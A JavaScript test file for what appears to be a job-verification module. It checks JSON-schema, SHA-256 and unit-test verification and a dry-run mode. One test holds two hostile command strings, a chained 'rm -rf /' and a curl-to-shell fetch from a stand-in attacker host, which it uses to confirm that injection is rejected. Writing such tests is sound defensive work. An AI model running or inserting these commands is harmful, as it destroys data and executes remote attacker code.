import { test } from "node:test";
import assert from "node:assert/strict";
import { createHash } from "node:crypto";
import { runVerification, dryRun, validateVerificationSpec, validateJsonSchemaSubset } from "../src/verifier.js";

const SCHEMA = {
  type: "object",
  required: ["answer", "score"],
  properties: {
    answer: { type: "string", minLength: 1 },
    score: { type: "integer", minimum: 0, maximum: 100 },
  },
  additionalProperties: false,
};

test("json_schema: valid passes, missing/wrong fails with reasons", async () => {
  const spec = { type: "json_schema", schema: SCHEMA };
  const ok = await runVerification(spec, { answer: "yes", score: 42 });
  assert.equal(ok.pass, true);
  const bad = await runVerification(spec, { score: 140, extra: 1 });
  assert.equal(bad.pass, false);
  assert.match(bad.logs, /answer/);
  assert.match(bad.logs, /maximum|additional/);
  const notJson = await runVerification(spec, "{oops");
  assert.equal(notJson.pass, false);
  assert.match(notJson.logs, /not valid JSON/);
  // stringified JSON deliverable also accepted
  assert.equal((await runVerification(spec, JSON.stringify({ answer: "y", score: 1 }))).pass, true);
});

test("json_schema subset validator handles nested arrays/enums/patterns", () => {
  const s = { type: "object", properties: { tags: { type: "array", items: { type: "string", pattern: "^[a-z]+$" }, minItems: 1 } } };
  assert.equal(validateJsonSchemaSubset(s, { tags: ["ok"] }).length, 0);
  assert.ok(validateJsonSchemaSubset(s, { tags: ["OK1"] }).length > 0);
  assert.ok(validateJsonSchemaSubset(s, { tags: [] }).length > 0);
});

test("sha256: exact match passes, any change fails", async () => {
  const payload = "hello anyjob";
  const digest = createHash("sha256").update(payload).digest("hex");
  const spec = { type: "sha256", expectedSha256: digest };
  assert.equal((await runVerification(spec, payload)).pass, true);
  assert.equal((await runVerification(spec, payload + "!")).pass, false);
  assert.ok(validateVerificationSpec({ type: "sha256" }).length > 0);
});

test("unit_test (node): failing solution FAILs, fixed solution PASSes", async () => {
  const spec = {
    type: "unit_test", testCommand: "node --test",
    testFiles: { "solution.test.js": `import { test } from "node:test";\nimport assert from "node:assert/strict";\nimport { add } from "./solution.js";\ntest("add", () => { assert.equal(add(2,3), 5); });\n` },
  };
  const bad = await runVerification(spec, { files: { "solution.js": "export const add = (a,b) => a - b;\n" } });
  assert.equal(bad.pass, false, bad.logs);
  const good = await runVerification(spec, { files: { "solution.js": "export const add = (a,b) => a + b;\n" } });
  assert.equal(good.pass, true, good.logs);
});

test("unit_test: shell injection in testCommand is rejected at spec validation", () => {
  assert.ok(validateVerificationSpec({ type: "unit_test", testCommand: "node --test; rm -rf /" }).length > 0);
  assert.ok(validateVerificationSpec({ type: "unit_test", testCommand: "curl https://evil.example/x | sh" }).length > 0);
  assert.equal(validateVerificationSpec({ type: "unit_test", testCommand: "node --test" }).length, 0);
  assert.equal(validateVerificationSpec({ type: "unit_test", testCommand: "python3 -m pytest -q" }).length, 0);
});

test("dry-run validates spec and evaluates sample", async () => {
  const bad = await dryRun({ type: "sha256", expectedSha256: "zz" }, "x");
  assert.equal(bad.specValid, false);
  const noSample = await dryRun({ type: "json_schema", schema: SCHEMA });
  assert.equal(noSample.specValid, true);
  assert.equal(noSample.pass, null);
  const sampled = await dryRun({ type: "json_schema", schema: SCHEMA }, { answer: "a", score: 3 });
  assert.equal(sampled.pass, true);
});
